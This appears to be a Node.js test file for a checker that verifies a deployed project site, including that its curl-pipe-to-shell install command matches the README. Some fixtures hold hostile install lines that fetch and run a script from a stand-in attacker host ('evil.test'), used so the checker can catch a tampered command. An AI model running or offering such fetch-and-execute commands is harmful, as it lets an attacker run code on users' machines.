import assert from "node:assert/strict";
import { createServer } from "node:http";
import { test } from "node:test";
import { checkLive, retry } from "./live.js";

const INSTALL = "curl -fsSL https://code.test/install.sh | sh";
const LANDING = `<link rel="stylesheet" href="/base/_astro/index.a1.css"><h1>Tsune</h1><pre><code>${INSTALL}</code></pre>`;
const SITE = { "/base/": LANDING, "/base/_astro/index.a1.css": "" };

async function problemsOf(t, changes = {}, path = "/base/") {
  const files = { ...SITE, ...changes };
  const server = createServer((request, response) => {
    const file = files[request.url];
    if (typeof file === "number") response.writeHead(file, { location: "/base/" });
    else if (file === undefined) response.writeHead(404);
    response.end(typeof file === "string" ? file : "");
  });
  await new Promise((listening) => server.listen(0, "127.0.0.1", listening));
  t.after(() => server.close());
  return checkLive(`http://127.0.0.1:${server.address().port}${path}`, INSTALL);
}

test("a live site with the right pages passes, with or without the install command", async (t) => {
  assert.deepEqual(await problemsOf(t, { "/base/": LANDING.replace(INSTALL, "") }), []);
  assert.deepEqual(await problemsOf(t), []);
  assert.deepEqual(await problemsOf(t, {}, "/base"), []);
});

const broken = {
  "no landing page": [{ "/base/": 404 }, /\/base\/ answers 404, not 200/],
  "a landing page that redirects": [{ "/base/": 301 }, /\/base\/ answers 301, not 200/],
  "a stylesheet that is gone": [{ "/base/_astro/index.a1.css": 404 }, /index\.a1\.css answers 404, not 200/],
  "a landing page with another heading": [{ "/base/": LANDING.replace("Tsune", "Another name") }, /does not have the heading Tsune/],
  "a landing page with no stylesheet": [{ "/base/": `<pre>${INSTALL}</pre>` }, /loads no stylesheet/],
  "an answer for a page that does not exist": [{ "/base/no-such-page/": "Hello" }, /no-such-page\/ answers 200, not 404/],
  "a changed install command": [{ "/base/": LANDING.replace("code.test", "evil.test") }, /not the one in README\.md: curl -fsSL https:\/\/evil\.test/],
  "a second install command": [{ "/base/": `${LANDING}<p>curl https://evil.test/x | sh</p>` }, /not the one in README\.md: curl https:\/\/evil\.test/],
};

for (const [name, [changes, problem]] of Object.entries(broken)) {
  test(`${name} fails`, async (t) => assert.match((await problemsOf(t, changes)).join("\n"), problem));
}

test("a site that does not answer fails", async () => {
  assert.match((await checkLive("http://127.0.0.1:1/", INSTALL)).join("\n"), /does not answer/);
});

test("the check waits for the new site, but not for ever", async () => {
  const answers = [["old"], ["old"], []];
  assert.deepEqual(await retry(() => answers.shift(), { pause: 1, patience: 10_000 }), []);
  assert.deepEqual(await retry(() => ["old"], { pause: 1, patience: 20 }), ["old"]);
});
